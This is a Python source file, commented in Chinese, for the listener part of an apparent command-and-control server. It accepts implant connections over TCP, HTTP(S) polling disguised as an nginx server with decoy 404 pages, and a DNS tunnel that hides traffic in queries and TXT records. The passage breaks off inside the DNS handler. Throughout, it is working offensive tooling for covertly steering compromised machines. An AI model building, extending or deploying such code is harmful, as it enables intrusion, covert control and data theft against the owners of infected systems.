"""监听器：TCP 长连接、HTTP(S) 轮询、DNS 隧道、P2P 中继。

三种传输共用同一套握手与信封逻辑（core.TeamServer），差异只在「怎么搬字节」。
对标 Mythic 的 C2 profile 抽象，但用进程内插件实现，不引入容器编排。
"""

import asyncio
import base64
import os
import socket
import ssl
import struct
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

from ..common.protocol import (FrameReader, Handshake, ProtocolError, envelope,
                               parse_envelope, session_id_for, session_id_for_ip,
                               PROTO_VERSION, MSG_POLL, MSG_REGISTER, MSG_RELAY, PROTO_VERSION_SUITE, CRYPTO_SUITE_STANDARD)
from . import logs as yj_logs
from .registry import Session


# ------------------------------------------------------------ 握手读取辅助 --
async def read_hello(reader, magic_len=2):
    """从流里读一个完整的 HELLO，长度按第 3 字节的版本号决定。

    为什么要分两步读：HELLO 有多个合法长度（v2/v3/v4），
    版本号在第 3 个字节。一次 readexactly(83) 会让线上所有 v2 载荷卡住
    等 16 个永远不会到的字节；一次 readexactly(67) 又会把 v3 载荷的
    host_uid 留在缓冲区里，被当成下一帧的帧头，整条连接从此错位。

    只先读 3 字节的代价是可以忽略的：TCP 上载荷本来就是一个 write 把
    整个 HELLO 推出来，第二次 read 直接命中内核缓冲区。

    未知版本立刻抛错而不是继续等，否则一个乱发的字节就能占住 fd 到超时。
    """
    head = await reader.readexactly(4)
    if head[:magic_len] != b"YJ":
        raise ProtocolError("握手 MAGIC 不匹配")
    need = Handshake.hello_len_for(head[2])
    if need == 0:
        raise ProtocolError("不支持的协议版本: %d" % head[2])
    if head[2] == PROTO_VERSION_SUITE and head[3] != CRYPTO_SUITE_STANDARD:
        raise ProtocolError("不支持的密码套件: %d" % head[3])
    return head + await reader.readexactly(need - 4)


# ---------------------------------------------------------------- TCP 长连接 --
class TcpConn:
    """把 asyncio StreamWriter 包装成 TeamServer 期望的 send_frame 接口。

    线程安全：TeamServer 可能从操作员线程 / API 线程调用 send()，
    而 StreamWriter 只能在事件循环线程里操作，因此统一走
    call_soon_threadsafe 投递。
    """

    def __init__(self, loop, writer):
        self.loop = loop
        self.writer = writer

    def send_frame(self, blob: bytes):
        """投递一帧，返回是否真的交给了事件循环。

        返回值被 core.TeamServer.send 用来判断「要不要 mark_sent」。
        事件循环已关闭（服务端在 shutdown）时 call_soon_threadsafe 抛
        RuntimeError，此处吞掉并返回 False，让任务留在队列里等重连补投，
        而不是被误标成「已发送」后永久卡死。
        """
        try:
            self.loop.call_soon_threadsafe(self._write, blob)
            return True
        except Exception:
            return False

    def send_raw(self, payload: bytes):
        try:
            self.loop.call_soon_threadsafe(self._write, payload)
            return True
        except Exception:
            return False

    def _write(self, blob: bytes):
        try:
            self.writer.write(blob)
            self.loop.create_task(self.writer.drain())
        except Exception:
            pass

    def close(self):
        """主动断开这条连接。

        巡检线程（Registry.sweep）判定半开连接已死时会调它，必须真的把
        transport 关掉，否则 asyncio 那个 read() 任务永远挂着占一个 fd，
        反复掉线重连后 fd 耗尽（EMFILE），表现为「新连接连不上」。
        StreamWriter 只能在事件循环线程操作，所以走 call_soon_threadsafe。
        """
        def _do():
            try:
                self.writer.close()
            except Exception:
                pass
        try:
            self.loop.call_soon_threadsafe(_do)
        except Exception:
            pass


class TcpListener:
    # 并发处理中的 TCP 连接上限。达到上限后新连接直接关闭（不排队），
    # 防止连接洪水把 asyncio 任务数无限撑大；真实载荷远低于这个量级。
    MAX_CONNS = 1024

    def __init__(self, server, host, port, ssl_ctx=None):
        self.server = server
        self.host = host
        self.port = port
        self.ssl_ctx = ssl_ctx
        self._srv = None
        self._sem = None

    async def start(self):
        # 端口复用策略按平台区分：
        #
        # Windows：SO_REUSEADDR 允许两个进程同时 bind 同一端口，内核把新
        # 连接随机分给其中之一，植入体会被「另一个服务端」接管后立刻断开。
        # 必须独占绑定，所以 reuse_address=False。
        #
        # Linux：SO_REUSEADDR 只复用 TIME_WAIT 的端口，不会让两个进程同时
        # listen。关掉它反而会在重启时因 TIME_WAIT（60s）bind 失败
        # 部署后表现为「重启就起不来」。这里必须打开。
        self._sem = asyncio.Semaphore(self.MAX_CONNS)
        self._srv = await asyncio.start_server(
            self._handle, self.host, self.port, ssl=self.ssl_ctx,
            limit=1024 * 1024, reuse_address=(os.name != "nt"))
        return self._srv

    async def _handle(self, reader, writer):
        peer = writer.get_extra_info("peername")
        ip = peer[0] if peer else "?"
        sess = None
        # 本条连接自己的 conn 包装，全程不变。
        #
        # 不能用 sess.conn 代替：pending 分支里 sess.conn 还指着「老连接」，
        # 拿它当本连接的标识会让 finally 里的归属判断失效——探测连接断开时
        # 既清不掉自己的 pending，又可能误把正式通道标死。
        my_conn = TcpConn(asyncio.get_running_loop(), writer)
        loop = asyncio.get_running_loop()
        sem = self._sem
        if sem is None or sem.locked():
            # 并发已满：直接关连接，不再为它分配处理任务。
            yj_logs.get_logger("yitian.tcp").warning(
                "TCP 并发已满，拒绝新连接（cap=%d）" % self.MAX_CONNS,
                extra={"event_type": "conn.rejected", "component": "tcp",
                       "cap": self.MAX_CONNS})
            try:
                writer.close()
            except Exception:
                pass
            return
        await sem.acquire()
        try:
            # 1) 握手：读 HELLO
            #
            # 必须带超时。readexactly 在数据不足时会一直等，只要建连后发一个
            # 字节就能挂住一个连接，占一个 fd 加一个 task。公网端口上几百个
            # 慢速连接就能把监听器拖死。15 秒对真实载荷绰绰有余。
            #
            # 长度不再固定：v2 载荷发 67 字节，v3 发 83 字节，先读 3 字节
            # 拿版本号再补读剩余部分。按固定 83 字节读会让线上所有 v2 载荷
            # 卡在 readexactly 上等那 16 个永远不会来的字节，15 秒后超时断连
            # —— 表现就是「升级服务端之后老载荷全部掉线」。
            hello = await asyncio.wait_for(read_hello(reader), timeout=15)
            ack, ch, build_hex, host_hex = self.server.accept_hello(hello, ip, "tcp")
            writer.write(ack)
            await writer.drain()

            # 2) 绑定会话
            #
            # 只在「同 build_id 且同为 tcp 传输」时复用旧会话，这是断线
            # 重连的常态路径。必须带 transport 判断：同一份 payload 换个
            # 传输方式重连（或 http 会话残留）时，复用会把 http 会话的
            # channel 顶成 tcp 的，HTTP 那边下一次轮询直接解密失败。
            #
            # 注意：这里只挂 pending，不直接覆盖 sess.channel。
            # 握手只证明「服务端持有 psk」，不证明「客户端持有」——build_id
            # 是 HELLO 明文，谁都能拿它换到一个 ch。若在这里无条件覆盖，
            # 拿到 build_id 的人反复重连就能把在线会话的通道顶掉，真载荷
            # 下一帧解密失败被丢弃，表现为「在线但命令全超时」的 DoS。
            # 真正的通道升级在主循环里：用 pending 成功解开一帧才认。
            existing = self.server.registry.by_build(build_hex, ip, host_hex or None)
            reuse = existing is not None and existing.transport == "tcp"
            if reuse and existing.alive and existing.conn is not None \
                    and existing.ip and existing.ip != ip:
                # 同一个 build 的第二台机器上线。
                #
                # 会话键只有 build_id，两台跑同一份 payload 的机器算出来的
                # 键完全一样。复用会把前一台的正式通道换成这台的，前一台
                # 此后每一帧都解不开被静默丢弃（会话看着还是绿的在线的），
                # 等它自己超时重连又把通道抢回去——两台来回抢，控制台里
                # 永远只剩一台，另一边所有命令超时。
                # 连接还在、IP 又不是同一个，说明这是另一台机器，另开一条。
                reuse = False
            if reuse and host_hex and existing.host_uid \
                    and existing.host_uid != host_hex:
                # 同一个 NAT 出口后面的两台机器。
                #
                # 上面那条 IP 判断在这里完全失效：两台机器看到的外网 IP
                # 一模一样，于是第二条连接被当成「第一台重连」去复用它的
                # 会话，把第一台的通道顶掉，然后第一台重连又顶回来。
                # host_uid 是 MachineGuid 派生，跨机器必然不同，这是握手
                # 阶段唯一能分开两者的东西。
                reuse = False
            if reuse:
                sess = existing
                sess.ip = ip
                if host_hex:
                    sess.host_uid = host_hex
                sess.pending_channel = ch
                sess.pending_conn = my_conn
                sess.alive = True
                sess.last_seen = time.time() * 1000
                # 老通道还活着就继续用它收发，等新连接解出第一帧再切。
                if sess.channel is None:
                    sess.channel = ch
                    sess.conn = my_conn
                    sess.pending_channel = None
                    sess.pending_conn = None
                self.server.registry.publish("session_update", sess.info())
            else:
                sess = Session()
                sess.build_id = build_hex
                sess.ip = ip
                sess.host_uid = host_hex
                sess.transport = "tcp"
                sess.channel = ch
                sess.conn = my_conn
                if not self.server.registry.add(sess):
                    return
            self.server.store.log("info", sess.id, "TCP 连接建立 %s" % ip)

            # 3) 主循环
            #
            # 解帧优先用 pending 通道：能解开就说明这条新连接的对端持有 psk，
            # 此时才把它升级为正式通道（并接管 conn）。解不开就退回老通道，
            # 老通道能解说明来的是真载荷的旧连接，新连接只是噪声。
            # 两条都解不开 → 丢弃这一帧，不断连（断连会被当成探测信号）。
            fr = FrameReader()
            while True:
                data = await reader.read(65536)
                if not data:
                    break
                for sealed in fr.feed(data):
                    pt = None
                    used = None
                    if sess.pending_channel is not None:
                        try:
                            pt = sess.pending_channel.open(sealed)
                            used = sess.pending_channel
                        except ProtocolError:
                            pt = None
                    if pt is None and sess.channel is not None:
                        try:
                            pt = sess.channel.open(sealed)
                            used = sess.channel
                        except ProtocolError:
                            continue
                    if pt is None:
                        continue
                    # 升级：pending 解出了第一帧 → 它就是真载荷的新连接。
                    if used is not None and used is sess.pending_channel:
                        with sess.io_lock:
                            sess.channel = used
                            sess.conn = my_conn
                            sess.pending_channel = None
                            sess.pending_conn = None
                        self.server.registry.publish("session_update", sess.info())
                    try:
                        env = parse_envelope(pt)
                    except ProtocolError:
                        continue
                    resp = self.server.handle(sess, env)
                    for r in resp:
                        writer.write(used.seal(r))
                    if resp:
                        await writer.drain()
                    sess.last_seen = time.time() * 1000
        except (asyncio.IncompleteReadError, ConnectionResetError, BrokenPipeError):
            pass
        except Exception as exc:
            if self.server.cfg.get("debug"):
                print("[tcp] 异常:", exc)
        finally:
            # 只在「这条连接仍是会话的当前连接」时才处理收尾。
            #
            # 竞态：植入体重连时新连接已把 sess.conn 换成自己的 writer，
            # 随后旧连接的 finally 才执行。无条件 registry.remove(sess.id)
            # 会把刚上线的新会话立刻删掉，表现为上线一瞬间又消失。
            #
            # 这里只标死、不摘除。摘除权归 Registry.sweep 独占，它在判静默后
            # 还要留 KEEP_DEAD 秒给重连复用同一条会话。直接 remove 会让载荷
            # 重连时变成全新会话，控制台里同一台机器反复闪断。
            #
            # pending 通道也要单独清：一条没解出任何帧就断掉的探测连接，
            # 会把自己的 pending_channel 留在会话上。不清的话它会一直挂着，
            # 后续真载荷重连时又被新 pending 覆盖，等于给每个探测者留了个
            # 可被反复写入的槽位（虽然顶不掉正式通道，但没必要留着）。
            if sess is not None and sess.pending_conn is not None \
                    and sess.pending_conn is my_conn:
                sess.pending_channel = None
                sess.pending_conn = None
            if sess is not None and sess.conn is my_conn:
                sess.alive = False
                sess.conn = None
                # 正式通道随连接一起失效。留着它会让「会话还 alive、但 conn 是
                # None」这种半死状态被下一轮 push 用到，send_frame 直接抛。
                # 清掉后由 pending 或重连重新挂，语义更干净。
                sess.channel = None
                self.server.store.mark_dead(sess.id)
                self.server.store.log("warn", sess.id, "TCP 断开")
                self.server.registry.publish("session_lost",
                                             {"id": sess.id, "reason": "tcp disconnect"})
            try:
                writer.close()
            except Exception:
                pass
            sem.release()


# ------------------------------------------------------------------ HTTP 轮询 --
class _ExclusiveHTTPServer(ThreadingHTTPServer):
    """端口复用策略按平台区分（Windows 与 Linux 语义相反）。

    Windows 的 SO_REUSEADDR 允许第二个进程 bind 同一地址端口，内核把新
    连接随机分给其中一个。两个 serve 实例并存时，植入体会连到「不是自己
    握手状态」的那个，握手直接失败，所以 Windows 必须关掉。

    Linux 的 SO_REUSEADDR 只允许复用 TIME_WAIT 状态的端口，不会允许
    两个进程同时 listen。关掉它的唯一后果是：重启服务时旧连接还在
    TIME_WAIT（60 秒），bind 直接 EADDRINUSE，部署到服务器后表现为
    「改完代码重启就起不来，等一分钟又好了」，排查成本极高。
    """

    allow_reuse_address = (os.name != "nt")
    daemon_threads = True
    # 每个连接一个线程，必须有上限：慢连接 / 连接洪水不能无限起线程。
    # 超限时直接关闭新连接，不排队；正常载荷轮询远低于这个数。
    request_cap = 256

    def __init__(self, *args, **kwargs):
        self._req_slots = threading.BoundedSemaphore(self.request_cap)
        ThreadingHTTPServer.__init__(self, *args, **kwargs)

    def process_request(self, request, client_address):
        if not self._req_slots.acquire(blocking=False):
            try:
                self.shutdown_request(request)
            except Exception:
                pass
            return
        try:
            ThreadingHTTPServer.process_request(self, request, client_address)
        except Exception:
            self._req_slots.release()
            raise

    def process_request_thread(self, request, client_address):
        try:
            ThreadingHTTPServer.process_request_thread(self, request, client_address)
        finally:
            self._req_slots.release()


class HttpListener:
    """极简 HTTP 传输。

    植入体每轮:
        POST <uri_poll>   body = 加密封帧（内含 POLL 或 REGISTER）
        响应             body = 若干加密封帧拼接（内含 TASK）
    握手单独走 POST /__yj_hs，避免每次轮询重算。

    为何不依赖 Cookie: 部分企业代理会剥离/改写 Cookie；用 build_id 派生
    的 session 标识放在请求头里更稳，且服务端仍以 AEAD 认证为准。
    """

    def __init__(self, server, host, port, ssl_ctx=None):
        self.server = server
        self.host = host
        self.port = port
        self.ssl_ctx = ssl_ctx
        self._httpd = None
        self._thread = None
        self.scheme = "https" if ssl_ctx else "http"

    def start(self):
        listener = self

        class Handler(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"
            server_version = "nginx"
            sys_version = ""

            def log_message(self, *a):
                pass

            # 单请求体上限 1 MiB。原实现直接 int(Content-Length) 后
            # rfile.read(n)：负数会读到 EOF 前全部字节，超大值会让
            # 慢速客户端占着线程持续吃内存（HTTP 监听器是 threading，
            # 一个连接一个线程）。正常轮询/分片帧远小于 1 MiB。
            MAX_BODY = 1024 * 1024
            timeout = 20        # StreamRequestHandler.setup 会据此设 socket 超时

            def _read_body(self):
                raw = self.headers.get("Content-Length") or 0
                try:
                    n = int(raw)
                except (TypeError, ValueError):
                    raise ValueError("Content-Length 非整数")
                if n < 0:
                    raise ValueError("Content-Length 为负")
                if n > self.MAX_BODY:
                    raise ValueError("Content-Length 超限")
                return self.rfile.read(n) if n else b""

            def do_GET(self):
                self._dispatch()

            def do_POST(self):
                self._dispatch()

            def _dispatch(self):
                try:
                    body = self._read_body()
                except Exception:
                    # 体积/长度非法时不能只回 400 就继续复用连接
                    # 剩下的字节还留在 socket 里，keep-alive 上下一个
                    # 请求会从半截数据开始解析，表现成一串莫名 400。
                    self.close_connection = True
                    try:
                        self.send_error(400)
                    except Exception:
                        pass
                    return
                try:
                    status, payload = listener.handle_request(
                        self.path, dict(self.headers), body,
                        self.client_address[0])
                except Exception:
                    status, payload = 500, b""
                self.send_response(status)
                self.send_header("Content-Type", "application/octet-stream")
                self.send_header("Content-Length", str(len(payload)))
                self.send_header("Cache-Control", "no-store")
                self.end_headers()
                if payload:
                    self.wfile.write(payload)

        httpd = _ExclusiveHTTPServer((self.host, self.port), Handler)
        httpd.daemon_threads = True
        if self.ssl_ctx:
            httpd.socket = self.ssl_ctx.wrap_socket(httpd.socket, server_side=True)
        self._httpd = httpd
        self._thread = threading.Thread(target=httpd.serve_forever, daemon=True)
        self._thread.start()
        return httpd

    def stop(self):
        if self._httpd:
            self._httpd.shutdown()

    # -------------------------------------------------------------- 请求处理 --
    def handle_request(self, path, headers, body, ip):
        srv = self.server
        cfg = srv.cfg

        # 1) 握手
        if path.rstrip("/") in ("/__yj_hs", "/__yj/handshake"):
            # 长度按版本判定，不能写死 Handshake.HELLO_LEN。
            # HTTP 这边载荷是把整个 HELLO 塞在 body 里一次发完的，所以
            # 收到多少字节就是多少，直接按版本校验即可；写死 83 会让
            # 线上所有 v2 载荷的握手全部 400，等于升级服务端之后
            # 老载荷集体失联。
            ver = Handshake.peek_version(body)
            if len(body) != Handshake.hello_len_for(ver):
                return 400, b""
            try:
                ack, ch, build_hex, host_hex = srv.accept_hello(body, ip, "http")
            except ProtocolError:
                return 403, b""
            # v3 载荷的会话名由 host_uid 派生（sid3），v2 仍是按 build_id。
            # 必须和植入体自己算出来的一致：HTTP 轮询靠 X-Yj-Session 找回
            # 自己的会话，同 NAT 两台机器若都叫 base_sid，数据帧阶段就分不出
            # 是谁的轮询，后一台会把前一台的通道顶掉。
            from ..common.protocol import session_id_for_host
            base_sid = session_id_for(bytes.fromhex(build_hex))
            sid = base_sid
            if host_hex:
                sid = session_id_for_host(bytes.fromhex(build_hex),
                                          bytes.fromhex(host_hex))
            # 找会话的键是「植入体自报的名字 + 来源 IP」。
            #
            # 植入体的名字只由 build_id（v3 再拌 host_uid）算出，两台跑同一份
            # payload 的机器名字可能一样。只 get(sid) 的话第二台会拿到第一台
            # 的会话对象，把它的 pending 通道和 ip 覆盖掉，第一台此后每次
            # 轮询都解密失败、被静默丢弃——控制台里只剩最后上线的那一台。
            #
            # 同一个 NAT 出口后面的两台机器连 IP 都一样，by_alias 也分不开，
            # 这时要靠 host_uid：v3 载荷在握手 body 里就带上了，比 REGISTER
            # 早一个请求，正好赶上建会话这个时点。
            sess = srv.registry.by_host(host_hex, ip, build_hex) if host_hex else None
            if sess is not None and sess.transport not in ("http", "https"):
                sess = None
            if sess is None:
                sess = srv.registry.by_alias(sid, ip)
            if sess is not None and host_hex and sess.host_uid \
                    and sess.host_uid != host_hex:
                # 同名同 IP 但主机指纹不同：同 NAT 后面的另一台机器，不能
                # 复用它的会话，否则 pending_channel 会把先上线的通道顶掉。
                sess = None
            if sess is not None and sess.transport not in ("http", "https"):
                # 同一 build 却在别的传输上跑（先投了 TCP 样本又投 HTTP
                # 样本）。不能复用：换掉 channel 会让 TCP 那条长连接的
                # 下一帧解密失败，表现为「会话还在但命令全超时」。
                sess = None
            if sess is None:
                cand = srv.registry.get(sid)
                if cand is not None and cand.transport in ("http", "https") \
                        and cand.ip == ip \
                        and (not host_hex or not cand.host_uid
                             or cand.host_uid == host_hex):
                    sess = cand
            if sess is None:
                # 名字被另一台占着（同 build 不同 IP / 同 build 同机又跑 TCP）
                # 就派生第二个名字。不能用同一个 sid 建新会话：
                # registry.add 是往 dict 里塞，同键会把那台真在跑的会话
                # 整个顶掉。
                new_sid = sid
                if srv.registry.get(new_sid) is not None:
                    new_sid = session_id_for_ip(bytes.fromhex(build_hex), ip)
                if srv.registry.get(new_sid) is not None:
                    import uuid
                    new_sid = uuid.uuid4().hex[:16]
                    while srv.registry.get(new_sid) is not None:
                        new_sid = uuid.uuid4().hex[:16]
                sess = Session(new_sid)
                sess.build_id = build_hex
                sess.transport = "http"
                sess.ip = ip
                sess.alias = sid
                sess.host_uid = host_hex
                # 注册失败（容量满）必须显式回绝。
                #
                # 不能忽略返回值：会话没进注册表却照样返回 200 + ack，
                # 植入体认为握手成功，随后每次轮询带 X-Yj-Session 来找，
                # registry.get 永远 None，一路 404。
                # 回 503 让它走重连退避。
                if not srv.registry.add(sess):
                    return 503, b"<html><body>Service Unavailable</body></html>"
            # 不直接覆盖 sess.channel：同 TCP，握手只证明服务端持有 psk。
            # HTTP 是轮询式，没有长连接可挂，pending 的验证发生在下一帧
            # 解封时（见下面的数据帧分支）——那一帧若能用新 ch 解开，
            # 才把它升级为正式通道。
            sess.pending_channel = ch
            sess.transport = "http"
            sess.ip = ip
            if host_hex:
                sess.host_uid = host_hex
            sess.alive = True
            sess.last_seen = time.time() * 1000
            srv.store.log("info", sess.id, "HTTP 握手 %s" % ip)
            return 200, ack

        # 2) 数据帧
        sess_id = headers.get("X-Yj-Session") or headers.get("x-yj-session")
        sess = srv.registry.get(sess_id) if sess_id else None
        if sess is not None and sess.ip and sess.ip != ip:
            # 同名会话属于另一台机器（同一份 payload 的确定性 sid 相同），
            # 不能拿它的通道解这一帧——序号会对不上，两台的轮询互相踩。
            sess = None
        if sess is None and sess_id:
            # 会话被 rekey 过（同一 build 的另一台机器上线时换过 id），
            # 植入体手里还是老名字。按「老名字 + 同 IP」认回来。
            sess = srv.registry.by_alias(sess_id, ip)
        if not sess or (not sess.channel and not sess.pending_channel):
            # 未握手：返回伪装内容
            return 404, b"<html><body>404 Not Found</body></html>"
        # 植入体发来的是完整帧（4 字节长度 + 密文），先解帧再解密
        frames = FrameReader().feed(body)
        if not frames:
            return 400, b""
        sess.last_seen = time.time() * 1000
        srv.registry.touch(sess.id)
        resp = []
        # 串行化整段「解密 → 分派 → 加密」。并发轮询下 SecureChannel 的
        # 序号状态不是原子的，两条请求同时处理同一帧会让同一条命令被执行
        # 两次（详见 registry.Session.io_lock 的注释）。
        with sess.io_lock:
            for sealed in frames:
                # 先试 pending：能解开说明握手方确实持有 psk，升级为正式通道。
                # 解不开就退回老通道（真载荷的后续轮询仍走老通道）。
                ch = sess.pending_channel
                pt = None
                if ch is not None:
                    try:
                        pt = ch.open(sealed)
                    except ProtocolError:
                        pt = None
                if pt is None:
                    ch = sess.channel
                    if ch is None:
                        continue
                    try:
                        pt = ch.open(sealed)
                    except ProtocolError:
                        continue
                if ch is sess.pending_channel:
                    sess.channel = ch
                    sess.pending_channel = None
                try:
                    env = parse_envelope(pt)
                except ProtocolError:
                    continue
                resp.extend(srv.handle(sess, env))
            blob = b"".join(sess.channel.seal(r) for r in resp)
        return 200, blob


# ------------------------------------------------------------------ DNS 隧道 --
def _b32(raw: bytes) -> str:
    return base64.b32encode(raw).decode("ascii").lower().rstrip("=")


def _unb32(txt: str) -> bytes:
    s = txt.upper()
    return base64.b32decode(s + "=" * ((-len(s)) % 8))


class DnsListener:
    """DNS 隧道：查询名承载上行，TXT 记录承载下行。

    设计约束: 单个 label ≤ 63 字节、整名 ≤ 253 字节，所以分块。
    用 base32(小写) 编码，避免大小写/特殊字符问题（也兼容部分中间件）。

    查询名格式
        <sid16>.<seq2>.<flag>.<b32chunk...>.<domain>
            sid16   会话 ID（由 build_id 确定性派生，与 HTTP 一致）
            seq2    本消息内的分块序号，两位十六进制
            flag    'm' 后续还有分块 / 'l' 最后一块 / 'p' 拉取下一页响应
            b32     该块数据（flag='p' 时为空）

    响应
        最多 16 条 TXT，每条 rdata = page(1) | more(1) | data(≤200)
        客户端若见到 more=1，用 flag='p' 再拉下一页，seq2 即页码。

    定位：低带宽信令通道（上线 / 取任务 / 回传小结果）。大文件走 TCP/HTTP。
    """

    MAX_TXT = 200
    MAX_RECORDS = 16

    # 重组缓冲与分页缓存的硬上限。
    #
    # 原实现用 sid 作唯一键且完全无界：任何人伪造查询就能往 _bufs /
    # _pages 里塞条目，撑爆内存。DNS 是 UDP，源 IP 可以随便伪造，
    # 所以这里的键必须带上 peer_ip，否则同一 sid 的不同来源会互相
    # 拼包、互相覆盖分页，正常载荷反而被搅坏。
    MAX_BUF = 64 * 1024        # 单槽上行重组上限
    MAX_KEYS = 2048            # 槽总数上限，打满整体回收

    def __init__(self, server, host, port, domain):
        self.server = server
        self.host = host
        self.port = port
        self.domain = domain.lower().strip(".")
        self._sock = None
        self._thread = None
        self._bufs = {}      # (sid, peer) -> bytearray   上行重组
        self._pages = {}     # (sid, peer) -> list[bytes] 下行分页缓存
        self._lock = threading.Lock()

    def start(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind((self.host, self.port))
        self._sock = sock
        self._thread = threading.Thread(target=self._loop, daemon=True)
        self._thread.start()
        return sock

    def stop(self):
        if self._sock:
            try:
                self._sock.close()
            except Exception:
                pass

    def _loop(self):
        while True:
            try:
                data, addr = self._sock.recvfrom(4096)
            except OSError:
                return
            try:
                resp = self._handle(data, addr)
                if resp:
                    self._sock.sendto(resp, addr)
            except Exception:
                continue

    # ------------------------------------------------------------ DNS 解析 --
    @staticmethod
    def _parse_query(data):
        if len(data) < 12:
            return None, None
        tid = data[:2]
        if struct.unpack(">H", data[4:6])[0] != 1:
            return tid, None
        i, labels = 12, []
        while i < len(data):
            ln = data[i]
            if ln == 0:
                i += 1
                break
            labels.append(data[i + 1:i + 1 + ln].decode("latin-1"))
            i += 1 + ln
        if i + 4 > len(data):
            return tid, None
        qtype = struct.unpack(">H", data[i:i + 2])[0]
        return tid, (".".join(labels), qtype, i + 4)

    @staticmethod
    def _nxdomain(tid, data):
        return tid + b"\x81\x83" + data[4:6] + b"\x00" * 6

    def _handle(self, data, addr):
        tid, parsed = self._parse_query(data)
        if not tid or not parsed:
            return None
        name, qtype, qend = parsed
        question = data[12:qend]
        lower = name.lower()
        if not lower.endswith("." + self.domain):
            return self._nxdomain(tid, data)
        prefix = lower[:-(len(self.domain) + 1)].split(".")
        if len(prefix) < 3:
            return self._nxdomain(tid, data)

        sid = prefix[0]
        try:
            seq = int(prefix[1], 16)
        except ValueError:
            return self._nxdomain(tid, data)
        flag = prefix[2]
        blob = b""
        if flag != "p" and len(prefix) > 3:
            try:
                blob = _unb32("".join(prefix[3:]))
            except Exception:
                blob = b""

        sess = self.server.registry.get(sid)
        if sess is not None and sess.ip and sess.ip != addr[0]:
            # 名字撞上但来源不同：另一台同 build 的机器，别碰它的通道。
            sess = None
        if sess is None:
            # 会话被 rekey 过（另一台同 build 的机器上线时换过 id），
            # 植入体手里还是编译期算出的老 sid。
            sess = self.server.registry.by_alias(sid, addr[0])
        # 键必须带来源 IP：DNS 走 UDP，源地址可伪造，只用 sid 做键会让
        # 不同来源的包被拼进同一个缓冲区，也能被用来跨源覆盖分页。
        key = (sid, addr[0])

        # ---- 拉取后续响应页 ----
        if flag == "p":
            with self._lock:
                pages = self._pages.get(key) or []
            if seq >= len(pages):
                return self._txt_reply(tid, question, [])
            # base_page=seq：客户端 _assemble(recs, page=seq) 只收
            # rdata[0] == seq 的记录，页码标错就等于这一页白拉。
            return self._txt_reply(tid, question, [pages[seq]],
                                   more=(seq + 1 < len(pages)), base_page=seq)

        # ---- 上行重组 ----
        with self._lock:
            # 槽位打满就整体回收。丢弃所有进行中的重组会打断正在传输的
            # 载荷，但这只会在被刷爆时发生；不回收的话进程直接 OOM。
            if len(self._bufs) + len(self._pages) > self.MAX_KEYS:
                self._bufs.clear()
                self._pages.clear()
            buf = self._bufs.setdefault(key, bytearray())
            if len(buf) + len(blob) > self.MAX_BUF:
                # 超限说明这一槽已经不可信，清掉重来，别让它无限长。
                self._bufs[key] = bytearray()
                return self._empty_reply(tid, question)
            buf += blob
            if flag == "m":
                return self._empty_reply(tid, question)
            payload = bytes(buf)
            self._bufs[key] = bytearray()

        if not payload:
            return self._empty_reply(tid, question)

        # ---- 握手 ----
        # 长度按版本判：v2 载荷 67 字节、v3 载荷 83 字节。写死
        # Handshake.HELLO_LEN 会让线上所有 v2 载荷的握手包被当成数据帧，
        # 走下面的 FrameReader 分支解出一堆垃圾，整条 DNS 通道失联。
        if payload[:2] == b"YJ" \
                and len(payload) == Handshake.hello_len_for(Handshake.peek_version(payload)):
            try:
                ack, ch, build_hex, host_hex = self.server.accept_hello(payload, addr[0], "dns")
            except ProtocolError:
                return self._nxdomain(tid, data)
            # 先按 host_uid 找：同 NAT 出口后面两台机器 sid 和 IP 都撞，
            # 只有握手包里这 16 字节能分开它们。build_id 必须一起传：
            # 同一台机器换过载荷时 host_uid 相同而 build_id 不同，只按
            # host_uid 会挂到旧 build 的会话上，之后每条命令都超时。
            #
            # 会话名和 HTTP 同一规则：v3 客户端用 host_uid 派生 sid3 当查询名，
            # 服务端建会话也必须用它当 id，否则同 NAT 第二台的数据帧仍按
            # 老名字 base_sid 查，只会查到第一台，命令全部超时。
            from ..common.protocol import session_id_for_host
            base_sid = session_id_for(bytes.fromhex(build_hex))
            known_sid = base_sid
            if host_hex:
                known_sid = session_id_for_host(bytes.fromhex(build_hex),
                                                bytes.fromhex(host_hex))
            sess = self.server.registry.by_host(host_hex, addr[0], build_hex) if host_hex else None
            if sess is not None and sess.transport != "dns":
                sess = None
            if sess is None:
                sess = self.server.registry.get(known_sid)
                if sess is not None and (sess.transport != "dns" or (
                        sess.ip and sess.ip != addr[0])):
                    # 同 HTTP：名字撞上但来源不同或是别的传输，别顶掉它的通道。
                    sess = None
            if sess is not None and host_hex and sess.host_uid \
                    and sess.host_uid != host_hex:
                sess = None
            if sess is None:
                sess = self.server.registry.by_alias(known_sid, addr[0])
            if sess is not None and (sess.transport != "dns" or (
                    host_hex and sess.host_uid and sess.host_uid != host_hex)):
                sess = None
            if sess is None:
                # 名字已被另一台占着就派生第二个名字，同键 add 会把那台
                # 真在跑的会话整个顶掉（dict 同键覆盖）。
                new_sid = known_sid
                if self.server.registry.get(new_sid) is not None:
                    from ..common.protocol import session_id_for_ip
                    new_sid = session_id_for_ip(bytes.fromhex(build_hex), addr[0])
                if self.server.registry.get(new_sid) is not None:
                    import uuid
                    new_sid = uuid.uuid4().hex[:16]
                    while self.server.registry.get(new_sid) is not None:
                        new_sid = uuid.uuid4().hex[:16]
                sess = Session(new_sid)
                sess.build_id = build_hex
                sess.transport = "dns"
                sess.ip = addr[0]
                sess.alias = known_sid
                sess.host_uid = host_hex
                # 同 HTTP：注册失败要回 NXDOMAIN 而不是假装握手成功。
                # DNS 没有状态码可用，NXDOMAIN 会让植入体按「解析失败」
                # 走重试路径，比给它一个 ack 然后永远拿不到响应好。
                if not self.server.registry.add(sess):
                    return self._nxdomain(tid, data)
            # 同 TCP/HTTP：只挂 pending，等下一帧解封成功再升级为正式通道。
            sess.pending_channel = ch
            sess.transport = "dns"
            sess.ip = addr[0]
            if host_hex:
                sess.host_uid = host_hex
            sess.alive = True
            sess.last_seen = time.time() * 1000
            self.server.store.log("info", sess.id, "DNS 握手 %s" % addr[0])
            return self._reply_pages(tid, question, key, ack)

        # ---- 数据帧 ----
        # 正式通道还没升级时（刚握完手、首帧未到），只要 pending 在也继续处理：
        # 首帧本身就是「证明持有 psk」的那一帧。
        if sess is None or (not sess.channel and not sess.pending_channel):
            return self._nxdomain(tid, data)
